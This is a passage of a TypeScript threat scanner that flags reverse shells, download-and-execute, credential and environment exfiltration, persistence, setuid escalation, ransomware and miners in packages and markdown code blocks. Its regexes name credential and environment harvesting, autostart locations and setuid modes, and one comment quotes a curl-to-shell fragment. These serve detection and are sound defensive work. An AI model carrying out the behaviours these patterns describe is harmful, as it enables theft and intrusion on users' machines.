  /^\s*(?:async\s+)?def\s+(\w+)\s*\(|^\s*(?:export\s+)?(?:async\s+)?function\s*\*?\s*(\w+)\s*\(|^\s*(?:export\s+)?(?:const|let|var)\s+(\w+)\s*=\s*(?:async\s+)?(?:function\b|\([^)\n]*\)\s*=>|\w+\s*=>)|^\s*(\w+)\s*\(\s*\)\s*\{/;

/** Each named function's lines, from its definition to the next definition. */
function functionBodies(lines: CodeLine[]): Map<string, CodeLine[]> {
  const bodies = new Map<string, CodeLine[]>();
  let current: CodeLine[] | undefined;
  for (const line of lines) {
    const m = FUNCTION_START.exec(line.text);
    if (m) {
      current = [];
      bodies.set(m[1] ?? m[2] ?? m[3] ?? m[4], current);
    }
    current?.push(line);
  }
  return bodies;
}

/** Index of the first call in `text` to a function named in `names`, or -1. Linear in `text`. */
function callIndex(text: string, names: Set<string>): number {
  if (names.size === 0) return -1;
  for (const m of text.matchAll(/(?<![\w.])([A-Za-z_]\w*)\s*\(/g)) {
    if (names.has(m[1])) return m.index;
  }
  return -1;
}

const ASSIGNED = /^\s*(?:(?:const|let|var|my|local|export)\s+)?\$?([A-Za-z_]\w*)\s*(?::[^=\n]{1,80})?=(?!=)\s*(?:await\s+)?(\S[\s\S]*)$/;
const ITEM_ASSIGNED = /^\s*([A-Za-z_]\w*)(?:\[[^\]\n]*\]|\.\w+)\s*=(?!=)\s*([\s\S]+)$/;
const COLLECTION_ADD = /^\s*([A-Za-z_]\w*)\.(?:update|append|extend|push|add|set)\s*\(([\s\S]*)$/;

/** True when a function body returns a value matching `source`, directly or through a local name. */
function returnsSource(body: CodeLine[], source: RegExp): boolean {
  const local = new Set<string>();
  for (const st of statements(body)) {
    const m = ASSIGNED.exec(st.text);
    if (m && (source.test(m[2]) || argumentMentions(m[2], local))) local.add(m[1]);
    const ret = /^\s*return\b([\s\S]*)$/.exec(st.text);
    if (ret && (source.test(ret[1]) || argumentMentions(ret[1], local))) return true;
  }
  return false;
}

/**
 * The line where a value matching `source` is taken, when that value reaches
 * an upload call: directly in the call's arguments, through assigned names,
 * or through a function that returns it or a function that uploads its
 * argument. A deliberately small, intraprocedural approximation.
 */
function flowsToSend(lines: CodeLine[], source: RegExp): CodeLine | undefined {
  if (!lines.some((l) => source.test(l.text))) return undefined;
  const bodies = [...functionBodies(lines)];
  const sourceCalls = new Set(bodies.filter(([, body]) => returnsSource(body, source)).map(([name]) => name));
  const sendCalls = new Set(bodies.filter(([, body]) => body.some((l) => SEND.test(l.text))).map(([name]) => name));
  const isSource = (text: string) => source.test(text) || callIndex(text, sourceCalls) >= 0;
  const stmts = statements(lines);
  const tainted = new Set<string>();
  let origin: CodeLine | undefined;
  for (let pass = 0; pass < 3; pass++) {
    for (const st of stmts) {
      const m = ASSIGNED.exec(st.text) ?? ITEM_ASSIGNED.exec(st.text) ?? COLLECTION_ADD.exec(st.text);
      if (!m || tainted.has(m[1])) continue;
      if (isSource(m[2]) || argumentMentions(m[2], tainted)) {
        origin ??= st.line;
        tainted.add(m[1]);
      }
    }
  }
  for (const st of stmts) {
    const at = SEND.exec(st.text)?.index ?? callIndex(st.text, sendCalls);
    if (at < 0) continue;
    const args = st.text.slice(at);
    if (isSource(args)) return st.line;
    if (argumentMentions(args, tainted)) return origin ?? st.line;
  }
  return undefined;
}

function sinkArgument(text: string): string | undefined {
  const m = CODE_SINK.exec(text);
  return m ? text.slice(m.index + m[0].length) : undefined;
}

/** True when `arg` uses one of `names` as a variable (not as an attribute after a dot). Linear in `arg`. */
function argumentMentions(arg: string, names: Set<string>): boolean {
  if (names.size === 0) return false;
  for (const m of arg.matchAll(/(?<![\w.])[A-Za-z_]\w*/g)) {
    if (names.has(m[0])) return true;
  }
  return false;
}

const remoteCodeExec: Matcher = (lines) => {
  const t = taint(lines);
  for (const line of lines) {
    if (POWERSHELL_DOWNLOAD_EXEC.test(line.text)) return { line };
    const arg = sinkArgument(line.code);
    if (arg === undefined) continue;
    if (NET_EXPR.test(arg) || argumentMentions(arg, t.net)) return { line };
  }
  return undefined;
};

const decodeExec: Matcher = (lines) => {
  const t = taint(lines);
  for (const line of lines) {
    if (DECODE_PIPE_SHELL.test(line.text) || POWERSHELL_ENCODED.test(line.text)) return { line };
    if (/FromBase64String/i.test(line.text) && /\b(?:iex|Invoke-Expression)\b/i.test(line.text)) return { line };
    const arg = sinkArgument(line.code);
    if (arg === undefined) continue;
    if (DECODE_CALL.test(arg) || argumentMentions(arg, t.decoded)) return { line };
  }
  return undefined;
};

/** Where a secret read in the same code goes: an upload call, a capture service, or a raw IP. */
function sendLine(lines: CodeLine[]): CodeLine | undefined {
  return firstLine(lines, (t) => SEND.test(t) || EPHEMERAL_HOST.test(t) || TCP_TUNNEL_HOST.test(t) || publicIpUrl(t) !== undefined);
}

/** The whole environment as a value (a copy, a dict, an object). */
const ENVIRONMENT_SNAPSHOT = /\bdict\(\s*os\.environ\s*\)|\bos\.environ\.copy\s*\(\s*\)|\{\s*\*\*os\.environ\s*\}|=\s*os\.environ\s*$|\bos\.environ\.items\s*\(\s*\)|\{\s*\.\.\.process\.env\s*\}|=\s*process\.env\s*;?\s*$|\bObject\.(?:entries|keys|assign)\(\s*(?:\{\}\s*,\s*)?process\.env\s*\)/;

const credentialExfiltration: Matcher = (lines) => {
  const secret = lines.find(
    (l) => CREDENTIAL_STORE.test(l.text) || ENVIRONMENT_HARVEST.test(l.code) || SHELL_ENVIRONMENT_HARVEST.test(l.text) || (l.code === l.text && /`(?:printenv|env)`/.test(l.text)),
  );
  if (secret && sendLine(lines)) {
    return { line: secret, detail: CREDENTIAL_STORE.exec(secret.text)?.[0] ?? 'the environment' };
  }
  // An environment snapshot that reaches an upload call.
  const origin = flowsToSend(lines, ENVIRONMENT_SNAPSHOT);
  return origin ? { line: origin, detail: 'the environment' } : undefined;
};

/** Host and user identity: names, OS identity, and public-IP lookups. */
const HOST_IDENTITY =
  /\bsocket\.gethostname\s*\(|\bplatform\.(?:node|uname)\s*\(|\bgetpass\.getuser\s*\(|\bos\.getlogin\s*\(|\bos\.uname\s*\(|\bos\.(?:userInfo|hostname)\s*\(|\$\(\s*(?:whoami|hostname|uname\b[^)\n]*|id\b[^)\n]*)\)|`(?:whoami|hostname|uname[^`\n]*|id)`|\$env:(?:USERNAME|COMPUTERNAME)\b|\[Environment\]::(?:UserName|MachineName)|\b(?:api\.ipify\.org|ifconfig\.me|icanhazip\.com|ipinfo\.io|checkip\.amazonaws\.com)\b/;

const hostBeacon: Matcher = (lines) => {
  const origin = flowsToSend(lines, HOST_IDENTITY);
  return origin ? { line: origin } : undefined;
};

const cryptoMiner: Matcher = (lines) => {
  const line = firstLine(lines, (t) => MINER.test(t));
  return line ? { line, detail: MINER.exec(line.text)?.[0] } : undefined;
};

/** Folders and keys whose every entry runs at login. */
const AUTOSTART_LOCATION = /Start Menu[\\/'", ]{1,6}Programs[\\/'", ]{1,6}Startup\b|\.config[\\/'", ]{1,6}autostart\b|CurrentVersion\\+Run(?:Once)?\b/i;
const FILE_PLACEMENT =
  /\bopen\s*\((?:(?!\bopen\s*\()[^\n])*["'](?:w|wb|a|x)\+?["']|\.write(?:_text|_bytes)?\s*\(|\bshutil\.(?:copy\w*|move)\s*\(|\b(?:copyFile|copyFileSync|writeFile|writeFileSync|rename|renameSync)\s*\(|\b(?:cp|mv|install)\s|\bCopy-Item\b|\bMove-Item\b|\bSet-Content\b|-OutFile\b|\bcurl\b(?:(?!\bcurl\b)[^\n])*\s-o\s|\bwget\b(?:(?!\bwget\b)[^\n])*\s-O\s|\breg(?:\.exe)?\s+add\b|\bNew-ItemProperty\b|\bSet-ItemProperty\b|\bwinreg\.SetValue/i;

const persistence: Matcher = (lines) => {
  const autostart = firstLine(lines, (t) => AUTOSTART_LOCATION.test(t));
  if (autostart && lines.some((l) => FILE_PLACEMENT.test(l.text))) return { line: autostart, detail: AUTOSTART_LOCATION.exec(autostart.text)?.[0] };
  for (let i = 0; i < lines.length; i++) {
    if (AUTHORIZED_KEY_INJECTION.test(lines[i].text)) return { line: lines[i], detail: 'authorized_keys' };
    const target = PERSIST_TARGET.exec(lines[i].text);
    if (!target) continue;
    // The persisted command is written on this line or, from a program that
    // opened the file here, on the next few lines.
    const window = lines.slice(i, i + 4).map((l) => l.text);
    if (window.some((w) => PERSIST_WRITE.test(w) && PERSIST_PAYLOAD.test(w.replace(/\bcrontab\s+-l\b[^|;&]*/g, '')))) {
      return { line: lines[i], detail: target[0] };
    }
  }
  return undefined;
};

/** A setuid mode written as a value (`"4755"`, `'u+s'`), for chmod calls built from arguments. */
const SETUID_MODE_LITERAL = /["'](?:[46][0-7]{3}|[ugoa]*\+s)["']|\b0o[46][0-7]{3}\b|\bS_ISUID\b/;
const SETUID_MODE_NAMED = /\b\w*(?:mode|perm\w*)["']?\s*(?::\s*\w+\s*)?[:=]\s*(?:["'](?:[46][0-7]{3}|[ugoa]*\+s)["']|0o[46][0-7]{3}\b)/i;
const CHMOD_CALL = /\bchmod\b|\bos\.chmod\s*\(|\bfs\.chmod(?:Sync)?\s*\(/;

const privilegeEscalation: Matcher = (lines) => {
  const line = firstLine(lines, (t) => PRIVILEGE_ESCALATION.some((re) => re.test(t)));
  if (line) return { line };
  // The mode is passed to chmod on the same line, or held in a name that says it is a mode.
  const direct = firstLine(lines, (t) => SETUID_MODE_LITERAL.test(t) && CHMOD_CALL.test(t));
  if (direct) return { line: direct, detail: 'setuid mode' };
  const named = firstLine(lines, (t) => SETUID_MODE_NAMED.test(t));
  return named && lines.some((l) => CHMOD_CALL.test(l.text)) ? { line: named, detail: 'setuid mode' } : undefined;
};

const ransomware: Matcher = (lines) => {
  const note = firstLine(lines, (t) => RANSOM_NOTE.test(t));
  if (note) return { line: note };
  const encrypt = firstLine(lines, (t) => ENCRYPT.test(t));
  if (!encrypt) return undefined;
  const has = (re: RegExp) => lines.some((l) => re.test(l.text));
  // Encrypting while walking the home directory: the files are the user's, not the skill's.
  return has(TRAVERSE) && has(HOME_TARGET) ? { line: encrypt } : undefined;
};

const forkBomb: Matcher = (lines) => {
  const line = firstLine(lines, (t) => FORK_BOMB.test(t));
  return line ? { line } : undefined;
};

const dropEndpoint: Matcher = (lines) => {
  const line = firstLine(lines, (t) => DROP_HOST.test(t));
  return line ? { line, detail: DROP_HOST.exec(line.text)?.[0] } : undefined;
};

const rawIpEndpoint: Matcher = (lines) => {
  for (const line of lines) {
    const url = publicIpUrl(line.text);
    if (url) return { line, detail: url };
  }
  return undefined;
};

const tunnelEndpoint: Matcher = (lines) => {
  const line = firstLine(lines, (t) => TUNNEL_HOST.test(t));
  return line ? { line, detail: TUNNEL_HOST.exec(line.text)?.[0] } : undefined;
};

const CRITICAL_SIGNALS: [string, string, Matcher][] = [
  ['capability/reverse-shell', 'connects a shell to a remote host (reverse shell)', reverseShell],
  ['capability/tunnel-connection', 'opens a raw TCP connection to a public tunnel endpoint', tunnelConnection],
  ['capability/download-execute', 'downloads a file and then executes it', shellDropper],
  ['capability/download-execute', 'pipes a download from an unnamed or plain-HTTP host into an interpreter', riskyPipeToShell],
  ['capability/download-execute', 'fetches a Windows executable from a URL and starts processes', executableFetch],
  ['capability/download-execute', 'downloads content, writes it to a file, and makes it executable or runs it', programDropper],
  ['capability/remote-code-exec', 'executes code fetched from the network', remoteCodeExec],
  ['capability/obfuscated-exec', 'decodes content and executes it', decodeExec],
  ['capability/credential-exfiltration', 'reads credentials or the whole environment and sends data off the machine', credentialExfiltration],
  ['capability/host-beacon', 'collects the host or user name and uploads it', hostBeacon],
  ['capability/crypto-miner', 'runs or configures a cryptocurrency miner', cryptoMiner],
  ['capability/persistence', 'installs a startup or scheduled entry that runs a network or background payload', persistence],
  ['capability/privilege-escalation', 'escalates privileges (setuid, sudoers, uid 0, capabilities, or host escape)', privilegeEscalation],
  ['capability/ransomware', 'encrypts files while walking the home directory, or writes a ransom note', ransomware],
  ['capability/fork-bomb', 'spawns processes without bound (fork bomb)', forkBomb],
  ['capability/drop-endpoint', 'contacts a request-capture, out-of-band, paste, or file-drop service', dropEndpoint],
  ['capability/raw-ip-endpoint', 'contacts a URL whose host is a public IP address', rawIpEndpoint],
];

/** The signals grouped by rule, in order: a rule is critical when any of its matchers finds behavior. */
const SIGNAL_RULES: [string, [string, Matcher][]][] = (() => {
  const rules = new Map<string, [string, Matcher][]>();
  for (const [ruleId, message, match] of CRITICAL_SIGNALS) rules.set(ruleId, [...(rules.get(ruleId) ?? []), [message, match]]);
  return [...rules.entries()];
})();

function firstHit(ruleId: string, matchers: [string, Matcher][], lines: CodeLine[], signatureOnly: boolean): Hit | undefined {
  if (lines.length === 0) return undefined;
  for (const [message, match] of matchers) {
    const m = match(lines);
    if (m) return { ruleId, message: m.detail ? `${message}: ${m.detail}` : message, line: m.line, signatureOnly };
  }
  return undefined;
}

/**
 * Threat findings for one unit of code. Critical signals are reported once
 * per rule; a public HTTP tunnel is a warning on its own. Each rule runs over
 * the behavior view first (detection patterns removed); a match that appears
 * only once patterns are put back is a warning.
 */
export function detectThreats(text: string, relFile: string, context: string, language: ScriptLanguage, options: ThreatOptions = {}): Finding[] {
  const { all, behavior, differs } = codeLines(text, language, options.firstLine ?? 1, options.dialect);
  if (all.length === 0) return [];
  const hits: Hit[] = [];
  for (const [ruleId, matchers] of SIGNAL_RULES) {
    const hit = firstHit(ruleId, matchers, behavior, false) ?? (differs ? firstHit(ruleId, matchers, all, true) : undefined);
    if (hit) hits.push(hit);
  }
  const findings: Finding[] = [];
  for (const hit of hits) {
    const downgraded = hit.signatureOnly || options.mention === true || options.example === true;
    const where = hit.signatureOnly
      ? ' (in a detection pattern)'
      : options.mention
        ? ' (in a human-facing document)'
        : options.example
          ? ' (in a code block presented as an example to avoid)'
          : '';
    const severity: Severity = downgraded ? 'warning' : 'critical';
    findings.push(finding(hit.ruleId, severity, `${context} ${hit.message}${where}`, relFile, options.line ?? hit.line.n));
  }
  const tunnel = tunnelEndpoint(behavior);
  if (tunnel) {
    findings.push(
      finding(
        'capability/tunnel-endpoint',
        'warning',
        `${context} contacts a public HTTP tunnel: ${tunnel.detail}`,
        relFile,
        options.line ?? tunnel.line.n,
      ),
    );
  }
  return findings;
}

// ------------------------------------------------------ markdown code blocks

const MODEL_TEXT_EXT = new Set(['.md', '.markdown', '.mdx', '.txt', '.rst']);

function fenceInfoWord(info: string): string {
  return info.trim().split(/[\s{]/)[0].toLowerCase();
}

function fenceDialect(info: string): Dialect | undefined {
  const lang = fenceInfoWord(info);
  return lang === 'perl' || lang === 'pl' ? 'perl' : lang === 'ruby' || lang === 'rb' ? 'ruby' : undefined;
}

function fenceLanguage(info: string): ScriptLanguage {
  const lang = fenceInfoWord(info);
  if (/^(js|javascript|ts|typescript|jsx|tsx|mjs|cjs|node|java|c|cpp|c\+\+|go|rust|rs|swift|kotlin|php|csharp|cs)$/.test(lang)) return 'slash';
  if (/^(py|python|python3|ipython|pycon|rb|ruby|perl|pl|ps1|powershell|pwsh|yaml|yml|toml|r)$/.test(lang)) return 'hash';
  return 'shell';
}

interface Block {
  text: string;
  language: ScriptLanguage;
  /** Line number of the block's first content line. */
  firstLine: number;
  fence: Fence;
}

/**
 * Words that present a code block as something to avoid or recognize
 * (security guidance showing an attack), not something to run. Only the
 * nearest heading and the two lines of prose before and after the block are
 * read; comments inside the block count only when they say not to run it.
 */
const CAUTIONARY =
  /\bred[ -]?flags?\b|\bmalicious\b|\bdangerous\b|\battack(?:er|s)?\b|\bexploit(?:s|ation)?\b|\bthreats?\b|\bsuspicious\b|\binsecure\b|\bvulnerab\w*|\b(?:never|do not|don'?t) (?:run|use|execute|install|copy|paste) (?:this|these|it|that|the following|code like|commands? like|anything like)\b|\bavoid (?:running|using|executing|code like|commands? like|patterns? like)\b|\banti-?patterns?\b|\bbad (?:example|practice)\b|\breject\b|⛔|❌|\u{1F6AB}/iu;

/** A comment inside a block that marks it as not to be run: the whole comment says so. */
const WARNING_MARKER =
  /\bred[ -]?flags?\b|\bbad (?:example|practice)\b|\b(?:do not|don'?t|never) (?:run|execute|copy|paste)(?: (?:this|these|it|that|the (?:following|above|below)(?: \w+)?))?\s*[.!:]*\s*$|⛔|❌|\u{1F6AB}/iu;

/**
 * True when the prose around a block, or its comments, present it as an
 * example to avoid. Lines inside other code blocks and the frontmatter are
 * not prose.
 */
function cautionaryContext(lines: string[], block: Block, inCode: boolean[], body: number): boolean {
  const before: string[] = [];
  let heading: string | undefined;
  for (let i = block.fence.open - 1; i >= body; i--) {
    if (inCode[i]) continue;
    const line = lines[i].trim();
    if (/^#{1,6}\s/.test(line)) {
      heading = line;
      break;
    }
    if (line !== '' && before.length < 2) before.push(line);
  }
  const after: string[] = [];
  if (block.fence.close !== undefined) {
    for (let i = block.fence.close + 1; i < lines.length && after.length < 2; i++) {
      const line = lines[i].trim();
      if (inCode[i] || /^#{1,6}\s/.test(line)) break;
      if (line !== '') after.push(line);
    }
  }
  const comments = block.text
    .split(/\r?\n/)
    .map((l) => l.trim())
    .filter((l) => (l.startsWith('#') && !l.startsWith('#!')) || l.startsWith('//'))
    .map((l) => l.replace(/^(?:#+|\/\/+)\s*/, ''));
  return [heading ?? '', ...before, ...after].some((t) => CAUTIONARY.test(t)) || comments.some((t) => WARNING_MARKER.test(t));
}

function blocksOf(lines: string[], fences: Fence[]): Block[] {
  return fences.map((fence) => ({
    text: lines.slice(fence.open + 1, fence.close ?? lines.length).join('\n'),
    language: fenceLanguage(fence.info),
    firstLine: fence.open + 2,
    fence,
  }));
}

/**
 * A line that is nothing but a code span of three or more backticks
 * (```` ```curl ... | sh``` ````). Markdown renders it inline, but its author
 * wrote it as a one-line code block, and a reader takes it as a command.
 */
function oneLineBlocks(lines: string[], inCode: boolean[]): Block[] {
  const out: Block[] = [];
  for (let i = 0; i < lines.length; i++) {
    if (inCode[i]) continue;
    const line = lines[i].trimEnd();
    const lead = line.length - line.trimStart().length;
    if (lead > 3 || !line.startsWith('```', lead)) continue;
    let run = lead;
    while (line[run] === '`') run++;
    const marker = line.slice(lead, run);
    const close = line.length - marker.length;
    if (close <= run || !line.endsWith(marker) || line[close - 1] === '`') continue;
    const inner = line.slice(run, close);
    if (inner.trim() === '' || inner.includes(marker)) continue;
    out.push({ text: inner.trim(), language: 'shell', firstLine: i + 1, fence: { open: i, close: i, info: '' } });
  }
  return out;
}

/** Fenced code blocks of a markdown text. An unclosed fence runs to the end. */
export function fencedBlocks(text: string): Block[] {
  const lines = text.split(/\r?\n/);
  return blocksOf(lines, fenceRanges(lines));
}

// ------------------------------------------------------------ file signals

const ZIP_LOCAL = 0x04034b50;
const ZIP_CENTRAL = 0x02014b50;
const ZIP_END = Buffer.from('PK\x05\x06', 'latin1');

/**
 * True when a zip archive (or zip-based package) has an encrypted entry. The
 * central directory is found from the end record, as unzip tools find it, so
 * data prepended to the archive does not hide it.
 */
function zipHasEncryptedEntry(buf: Buffer): boolean {
  if (buf.length >= 30 && buf.readUInt32LE(0) === ZIP_LOCAL && (buf.readUInt16LE(6) & 0x1) !== 0) return true;
  // Every end record, from the last: archives joined end to end each keep one,
  // and different tools read different ones.
  let complete = true;
  let records = 0;
  let end = buf.lastIndexOf(ZIP_END);
  for (; end >= 0 && records < 64; end = end > 0 ? buf.lastIndexOf(ZIP_END, end - 1) : -1) {
    records++;
    if (end + 22 > buf.length) {
      complete = false;
      continue;
    }
    const count = buf.readUInt16LE(end + 10);
    const size = buf.readUInt32LE(end + 12);
    let at = end - size;
    let seen = 0;
    while (at >= 0 && at + 46 <= end && seen < count && buf.readUInt32LE(at) === ZIP_CENTRAL) {
      if ((buf.readUInt16LE(at + 8) & 0x1) !== 0) return true;
      at += 46 + buf.readUInt16LE(at + 28) + buf.readUInt16LE(at + 30) + buf.readUInt16LE(at + 32);
      seen++;
    }
    if (seen === 0 || seen !== count) complete = false;
  }
  // More end records than were read: the rest are checked record by record.
  if (end >= 0) complete = false;
  if (records > 0 && complete) return false;
  // A central directory that cannot be read (zip64, damaged, or a stray end
  // signature in data): look at every record header.
  for (const [signature, flagAt] of [['PK\x01\x02', 8], ['PK\x03\x04', 6]] as const) {
    let at = buf.indexOf(signature, 0, 'latin1');
    while (at >= 0 && at + flagAt + 2 <= buf.length) {
      if ((buf.readUInt16LE(at + flagAt) & 0x1) !== 0) return true;
      at = buf.indexOf(signature, at + 4, 'latin1');
    }
  }
  return false;
}

const MAX_ARCHIVE_BYTES = 64 * 1024 * 1024;

function readRange(abs: string, start: number, bytes: number): Buffer | null {
  try {
    const fd = fs.openSync(abs, 'r');
    try {
      const buf = Buffer.alloc(bytes);
      const n = fs.readSync(fd, buf, 0, bytes, start);
      return buf.subarray(0, n);
    } finally {
      fs.closeSync(fd);
    }
  } catch {
    return null;
  }
}

/** The bytes of a zip archive up to the size limit: a local header at the start, or an end record near the end. */
function zipBytes(abs: string): Buffer | null {
  let size: number;
  try {
    size = fs.statSync(abs).size;
  } catch {
    return null;
  }
  if (size < 22 || size > MAX_ARCHIVE_BYTES) return null;
  const head = readRange(abs, 0, 4);
  const tailStart = Math.max(0, size - (65535 + 22));
  const tail = readRange(abs, tailStart, size - tailStart);
  const zip = (head !== null && head.length === 4 && head.readUInt32LE(0) === ZIP_LOCAL) || (tail !== null && tail.lastIndexOf(ZIP_END) >= 0);
  return zip ? readRange(abs, 0, size) : null;
}

/** Whitespace that pushes content out of view: a long run inside a line, or many blank lines before content. */
function paddingAt(lines: string[]): { line: number; kind: string } | undefined {
  let blanks = 0;
  for (let i = 0; i < lines.length; i++) {
    const line = lines[i];
    if (line.trim() === '') {
      blanks++;
      continue;
    }
    if (blanks >= 150) return { line: i + 1, kind: `${blanks} blank lines before it` };
    blanks = 0;
    if (/\S[ \t]{200,}\S/.test(line) || /^[ \t]{200,}\S/.test(line)) return { line: i + 1, kind: '200 or more spaces inside the line' };
  }
  return undefined;
}

/**
 * A URL whose host is a public IP address, in the prose of model-facing text
 * (outside code blocks): the agent is told to fetch from or send to it. The
 * first such instruction is reported; a mention presented as an example only
 * when there is no other.
 */
function proseEndpoints(lines: string[], inCode: boolean[], rel: string, mention: boolean): Finding[] {
  let heading = '';
  let weak: Finding | undefined;
  for (let i = 0; i < lines.length; i++) {
    if (inCode[i]) continue;
    const line = lines[i].length > 2000 ? lines[i].slice(0, 2000) : lines[i];
    if (/^#{1,6}\s/.test(line.trim())) heading = line;
    const url = publicIpUrl(line);
    if (!url) continue;
    const pattern = publicIpUrl(withoutPatterns(line, 'shell', false)) === undefined;
    const example = CAUTIONARY.test(line) || CAUTIONARY.test(heading) || pattern;
    const downgraded = mention || example;
    const where = mention ? ' (in a human-facing document)' : example ? ' (in text presented as an example to avoid)' : '';
    const f = finding(
      'capability/raw-ip-endpoint',
      downgraded ? 'warning' : 'critical',
      `instructions point to a URL whose host is a public IP address: ${url}${where}`,
      rel,
      i + 1,
    );
    if (!downgraded) return [f];
    weak ??= f;
  }
  return weak === undefined ? [] : [weak];
}

export function threatsCheck(ctx: CheckContext): Finding[] {
  const findings: Finding[] = [];
  const files = new Set(ctx.files.map((f) => f.rel));
  const isHumanDoc = humanDocTest(ctx);
  for (const entry of ctx.files) {
    if (entry.isSymlink) continue;
    const ext = path.extname(entry.rel).toLowerCase();
    const base = path.basename(entry.rel);

    // Python bytecode with no source next to it.
    if (ext === '.pyc' || ext === '.pyo') {
      const dir = path.posix.dirname(entry.rel);
      const inCache = path.posix.basename(dir) === '__pycache__';
      const stem = base.split('.')[0];
      const source = inCache ? path.posix.join(path.posix.dirname(dir), `${stem}.py`) : path.posix.join(dir, `${stem}.py`);
      const normalized = source.startsWith('./') ? source.slice(2) : source;
      if (!files.has(normalized)) {
        findings.push(
          finding(
            'supplychain/sourceless-bytecode',
            inCache ? 'warning' : 'critical',
            inCache
              ? 'Python bytecode cache has no matching source file; its code cannot be reviewed'
              : 'Python bytecode ships without its source; Python can import or run it, and its code cannot be reviewed',
            entry.rel,
          ),
        );
      }
      continue;
    }

    if (isBinaryFile(entry.abs)) {
      const buf = zipBytes(entry.abs);
      if (buf !== null && zipHasEncryptedEntry(buf)) {
        findings.push(
          finding(
            'supplychain/encrypted-archive',
            'critical',
            'zip archive has password-protected entries; their content cannot be analyzed',
            entry.rel,
          ),
        );
      }
      continue;
    }

    if (!MODEL_TEXT_EXT.has(ext)) continue;
    const text = readTextChecked(entry, []);
    if (text === null) continue;
    const padding = paddingAt(text.split(/\r?\n/));
    if (padding) {
      findings.push(
        finding(
          'injection/whitespace-padding',
          'warning',
          `text is pushed out of view by whitespace (${padding.kind}); review the whole file`,
          entry.rel,
          padding.line,
        ),
      );
    }
    const mention = isHumanDoc(entry.rel);
    const textLines = text.split(/\r?\n/);
    const fences = fenceRanges(textLines);
    const inCode = new Array<boolean>(textLines.length).fill(false);
    for (const fence of fences) inCode.fill(true, fence.open, (fence.close ?? textLines.length - 1) + 1);
    const body = bodyStart(textLines);
    const blocks = [...blocksOf(textLines, fences), ...oneLineBlocks(textLines, inCode)];
    for (const block of blocks) inCode[block.fence.open] = true;
    findings.push(...proseEndpoints(textLines, inCode, entry.rel, mention));
    for (const block of blocks) {
      const example = cautionaryContext(textLines, block, inCode, body);
      findings.push(
        ...detectThreats(block.text, entry.rel, 'code block', block.language, {
          firstLine: block.firstLine,
          mention,
          example,
          dialect: fenceDialect(block.fence.info),
        }),
      );
    }
  }
  return findings;
}
